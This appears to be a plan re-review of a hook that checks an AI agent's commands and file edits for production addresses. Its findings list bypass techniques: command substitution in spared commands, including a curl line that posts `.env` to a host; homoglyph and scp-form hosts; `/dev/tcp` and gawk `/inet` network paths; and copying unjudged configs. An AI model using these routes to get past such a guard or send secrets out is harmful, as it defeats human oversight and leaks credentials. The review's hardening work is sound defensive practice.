# Plan re-review t-10642LOQ of r3 (t-10628LOQ): release addresses and outgoing text, main and part b

Drafts: the main draft (35373 bytes) and part b (18305 bytes), as committed at bdfe2271. HEAD moved on to 80de10c1 during the review. `git diff --stat bdfe2271 HEAD` changes only the seams file (rulings on other drafts), so both drafts are unchanged. The prior review is t-10624LOQ.

## Verdict lines
- plan: blocker -- 5 blocking findings (1-5); failure_class: spec
- T1: blocker -- 2; fixes 7, 9, 12, 15
- T2: blocker -- 1, 3, 4, 5; fixes 6, 8, 10, 12, 14
- T3: fit_with_fixes -- 5 (no step proves the Edit `old` field)
- O2: blocker -- 1 (a body sent inside a substitution is never seen)
- O1, E3, M1, T4, L1: fit
- one road: blocker -- 3, 4. `ports`, `local`, `spare.*`, `local_values`, `fallback_split` and `verbs` judge more by default. `local_schemes` (7), `network_paths` (6) and `run_flags` (8) judge less, and so do the existing-path spare (4) and Bare's grammar (2), which are not lists.
- VARIETY: blocker -- 3: a token that is not an address stops a night or comparison stage. The only door there is "work on a local or verified target".
- factory node (`project differs:`, `free agent:`): fit -- each node carries both answers. T4 and L1 defer theirs to their drafts.
- tests (Q5): fit_with_fixes -- rows are missing for 1, 2, 4 and 5. The T2 (3) row "`old` absent -> `text` alone" pins a fail-open (5). Battery rows are missing (13).
- DUPLICATION AND CONSISTENCY: fit_with_fixes -- 12
- CODE QUALITY: none found -- plan gate, no code
- seams: fit_with_fixes -- 11; 5 touches PF4's Edit row
- readers: fit -- section 7 answers each file. aab731ef is an ancestor of HEAD. `base aab731ef is origin/main: no` (ed70127a); these are forge texts, so this does not block.
- Lead rulings: F3b (c) blocker -- 4. F15 (b) fit_with_fixes -- 14. F16 (a) blocker -- 3.
- owner word W-665LOQ: fit -- no word check. Live sites come only from project files (`--live`, `liveSearch`).
- contradictions: C9, C11, C12, C13 fit. C10 fails: (a) also judges `"github.com/x/y"` (3).
- class completeness: I walked these surfaces:
  - the address reader, against node, Python and curl
  - Bare's grammar: the scp form, colon forms, non-ASCII, a leading dot
  - sparing: substitution, name shadowing, copying writers, existing paths, `spare.suffixes` against IANA
  - every list's default
  - writes: an absent `old`, whole-file judging, links
  - Operands: encoding, and files only run
  - network paths: `/dev/tcp`, `/inet`, `file://host`
  - the OS axis (`\` paths) and the stage axis (the night door)
- probe: none -- plan gate, no code. Parser witnesses are in scratchpad/t-10642LOQ-1.

## Status of t-10624LOQ's findings
- 1: in part. Reading (ii) cuts its host at the (i) terminators (2). The `url-reader` battery kind is absent (13).
- 2: fixed. A new fail-open (5).
- 3: fixed. Its neighbour `/inet` is open (6).
- 4: largely fixed. Residuals: 1, 2, 6, 7 and 8.
- 5, 6, 7, 9, 10, 11, 12, 13: fixed. W-669LOQ is committed.
- 8: fixed for pipes. Substitution is open (1).

## Findings
1. **(blocking; T2 sparing, O2; SURFACE: a spared command that runs another program)**
   - `echo "$(curl -s https://prod.example.test)"`: `echo` is a spared row with no env word, run flag or redirect, and it is alone in its pipeline. Spared words get no Find (T2 (1) pins `grep -r https://prod... src` at exit 0). The call exits 0 and bash runs curl.
   - The same holds for backticks, `<(...)` and `>(...)`. `echo "$(curl -d @.env https://qa.example.test)"` also escapes O2.
   - Neighbours in one text: `grep() { curl "$1"; }; grep prod.example.test` and `export PATH=$PWD/bin:$PATH; cat prod.example.test`.
   - Neither draft says what `Commands` does with a substitution (Grep `substitut|\$\(`: no such hit; control `alias`: 1). N1b-1 says only "not a literal position".
   - Fix: a word holding `$(`, a backtick, `<(` or `>(` unspares its command, and its inner commands are judged. A function, alias or `PATH` definition unspares the rest of the text. Add T2 (1) and O2 (1) rows.
2. **(blocking; T1 `Find` (ii), `Bare`; SURFACE: host forms the readers cut or miss)**
   - (a) Reading (ii) cuts its host at the first (i) terminator.
     - Node and Python read `https://qa.example.test'.evil.test/` as host `qa.example.test'.evil.test`, under evil.test. They do the same for `,` `)` `;` `&` `"`.
     - Both drafted readings give `qa.example.test`, so the call is allowed.
     - curl rejects the URL ("Bad hostname"). Whether a resolver would send such a name is an estimate, not verified.
   - (b) Bare is `[user@]host[:port][/...]` with a digit port. It does not match:
     - `deploy@prod.example.test:/srv`, so `rsync -a dist/ deploy@prod.example.test:/srv` is not judged
     - `prod.example.test:o/r.git` (git)
     - `TCP:prod.example.test:443` (socat)
     - 1.6's own `git@evil.test:o/r.git`

     Find sees no scheme, so these exit 0 and nothing is named. The T2 (1) row `scp a deploy@prodbox:` -> refused does not follow from the grammar.
   - (c) The run class and Bare's labels are ASCII only.
     - `curl qа.example.test` (Cyrillic а) splits into the runs `q` and `.example.test`, so no host is found and the call exits 0. Node reads it as `xn--q-8sb.example.test`.
     - A web `{"url":"qа.example.test"}` passes the same way.
     - This contradicts 1.6, which refuses a non-ASCII host.
   - Fix:
     - (ii) judges the uncut host and strips only trailing terminators, so Canon refuses an unreadable one.
     - Bare reads each `:` piece and the scp form, as Canon does.
     - Runs and labels take non-ASCII letters, which Canon refuses.
     - Add T1 (1) and (3) rows.
3. **(blocking; F16 (a), C10, VARIETY; SURFACE: tokens that are not addresses read as hosts, and script lines not read)**
   - False reds, each traced through Bare -> not Spared -> `Allowed` unverified -> exit 2:
     - a Write of `tests/login.spec.ts` with `page.locator('div.main')` (a whole quoted string)
     - `@patch("app.client.get")`
     - `import "github.com/x/y"`, which C10 gives as (b)'s price only
     - `pytest tests/test_login.py`: Operands judges the project's own test file, selectors and comment URLs included
     - an Edit of a file whose comment cites a docs URL (whole resulting text). Estimate, not verified: Playwright's generated config header cites playwright.dev.
     - `mvn -Dtest=com.example.LoginTest test`
     - on a no-rows dialect, `Invoke-Pester .\tests\Login.Tests.ps1`: `\` cuts the path
   - At night or in comparison the door is "work on a local or verified target", and neither applies, so the stage stops. Elsewhere the door asks her to allow `com.example.logintest`.
   - Misses, neither named:
     - A Write of `run.sh` with the line `curl prod.example.test/api`, then `bash run.sh`. The line is neither a quoted string nor a key value.
     - A package.json script `"e2e": "BASE_URL=prod.example.test playwright test"`, then `npm run e2e`.
   - F16's stated price covers neither side, so the ruling rested on an incomplete price.
   - Fix, for the Lead's re-ruling:
     - In written text and Operands, Bare judges only values in key positions (`k: v`, `k = v`, `"k": "v"`).
     - A run script is read as exec text.
     - A Bare-only refusal gets a door that works on every stage.
     - The remainder is named.
     - Add a row per trace.
4. **(blocking; F3b (c); SURFACE: spared writers move unjudged text)**
   - Call 1: a Write of `free/t-1/evidence/pw.config.ts` with `baseURL: 'https://prod.example.test'` lands in `spare.places` and exits 0.
   - Call 2: `cp free/t-1/evidence/pw.config.ts tests/playwright.config.ts`. outward_write allows it on an opened row. `cp` is spared and gets no Operands, so the call exits 0.
   - Call 3: `npx playwright test` sends to production. `host_unproven` (4) names only the config the program finds, not the copy.
   - `mv` and `ln` do the same. A spared `touch prod.example.test` also makes the existing path that spares `curl prod.example.test`.
   - Fix: drop the `cp`, `mv`, `ln`, `touch` and `mkdir` rows. A missing row judges more: Operands reads the source, and Bare judges the new name. Add a T2 (3) row.
5. **(blocking; T2 `write`, T3; SURFACE: a declared field missing from the payload)**
   - "`old` absent -> `text` alone": if a harness build renames `old_string`, `Event.Old` is empty, t-10624LOQ finding 2 reopens, and nothing is named. T3 proves writes by Write only, so it stays PROVED.
   - Fix: a declared `old` missing from the payload -> refused as unsure. An empty `old` (a new file) keeps `text` alone. Alternatively, add a `refuse_url_edit` step.

Fixes (fix before merge; none blocks on its own):
6. (`network_paths`) gawk's `/inet/tcp/0/prod.example.test/80` starts with `/`, so it is spared. Source: the gawk manual; there is no gawk here to run. Line (5) names only another OS's paths. Add the `/inet/`, `/inet4/` and `/inet6/` rows, and make (5) read "a network path no row names".
7. (`local_schemes`) Node and Python read `file://prod.example.test/share/x` with host `prod.example.test`, which Windows opens as UNC. A `file` URL should be local only when its host is empty or `local`.
8. (`run_flags`) This is a deny sub-list inside an allow row. An unlisted run flag of a spared command has no line in (4). Add one.
9. (`spare.suffixes`) `java` is a delegated TLD (IANA 2026121900). Drop it, or name it and pin it with 1.6's set.
10. (Operands) A non-UTF-8 file yields no text targets and nothing is named. A UTF-16 `.ps1` passes. Decode it through N1c's view, or name it.
11. (seams) Two order lines disagree. The main section 2 has `N4 -> PF2 -> PF3 -> PF4 -> T1`, with T1 "Needs ... PF4". Profile part B (bdfe2271) has `N4 -> T1 -> PF2`. Only one can hold; the Lead edits one.
12. (duplication) T1's `--live` and `liveSearch` reads name no reader, although `local.ReadBounded` exists (store.go `readLimited`, "the one bounded confined read") and so does `readCapped` (launch.go). T2's DoD allows two read sites, operands.go and hook.go's write base, against S16's "one read". Name the reader and keep one site.
13. (battery) Section 3 lacks two rows:
    - the cli-args row "an argument that is itself a command" (1)
    - the link row: a Write through `free/t-1/docs/l.ts` -> `tests/playwright.config.ts` is judged (`paths.Resolve` runs EvalSymlinks)

    For forge/batteries.json, the Lead adds in this round:
    - kind `url-reader`: t-10624LOQ's three rows, plus "a character the host parser keeps but the reader cuts at"
    - kind `host-token`: "user@host:path", "SCHEME:host:port", "non-ASCII host"
14. (F15 (b)) "The next line's host-like value is judged on its own" fails for `.evil.test`, because Bare does not match a leading dot. `'https://qa.example.test' + '.evil.test'` passes. Add "joined at run time (concatenation, a template)" to (2).
15. (`Allowed`) State that `local` matches exactly. Add the row `http://localhost.evil.test/` -> refused.

## Seam and class notes
- PF4 carries the Edit `old` field (5). T2 owns the `claude-code.yaml` edit "after PF4" (11).
- Analogs outside the nodes' owns: none found.

## Spot-checks
- F14 is reproduced: e0-hooks.md row (2) lists Edit keys `file_path new_string old_string replace_all`.
- F15 is reproduced: grant.go `Record` has `Tools` (line 36) and `Servers` (line 39).
- F17: W-669LOQ is in `git show HEAD:forge/owner-words.yaml`.
- The rulings F3b (c), F15 (b) and F16 (a) are committed at bdfe2271.
- `url-reader` in forge/batteries.json: 0 hits (control `cli-args`: 1).
- factory/tools/hook has no shell.go yet (N1b-1 is unbuilt).

## Trail
- Read:
  - the brief, both drafts in full, the seams file, and t-10624LOQ
  - owner-words W-665LOQ and W-669LOQ
  - profile part B's order line and (vii), at HEAD and at bdfe2271
  - N1b draft lines 25-57
  - paths.go (EvalSymlinks at lines 29 and 76), store.go lines 270-292, launch.go lines 245-258, grant.go lines 20-39
  - e0-hooks.md row (2)
- Commands, in scratchpad/t-10642LOQ-1:
  - node `new URL` and Python `urlsplit` on `https://qa.example.test<X>.evil.test/`, with X in `' , ) ; & "`: host `qa.example.test<X>.evil.test`. On `file://prod.example.test/share/x`: `prod.example.test`.
  - curl `--resolve "qa.invalid'.evil.invalid:4431:127.0.0.1"`: "URL rejected: Bad hostname".
  - node `new URL("http://qа.example.test/")`: `xn--q-8sb.example.test`.
  - IANA tlds-alpha-by-domain.txt (1436 lines): of the 30 suffix rows, only `java` is a TLD (control: py, md, io and app found).
  - `git rev-parse`: HEAD 80de10c1, origin/main ed70127a. aab731ef is an ancestor of HEAD.
- DoD: `wc -c` gives 35373 and 18305. `refs.py check`: "refs: green".
